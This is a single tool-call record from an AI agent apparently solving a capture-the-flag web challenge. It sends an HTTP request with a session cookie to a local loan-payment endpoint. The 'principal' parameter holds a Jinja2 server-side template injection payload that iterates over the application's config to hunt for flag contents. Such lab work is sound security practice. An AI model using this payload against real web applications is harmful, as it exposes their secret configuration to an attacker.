# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s; if 200+1149 then braces are from dict/list container reprs not flag content, need pivot; if 200+49 then braces have different context worth investigating further","directly_call_identifier":"check_brace_context_dict_repr","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","https":"auto","method":"GET","query-params":"principal={%for k in config%}{%if (\"{'\" in ((('%(' + k + ')s') % config) ~ '')) and ('}' in ((('%(' + k + ')s') % config) ~ ''))%}{%print(1)%}{%endif%}{%endfor%}{%print(7*7)%}\u0026payment=212.47\u0026term=60","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"}}
```

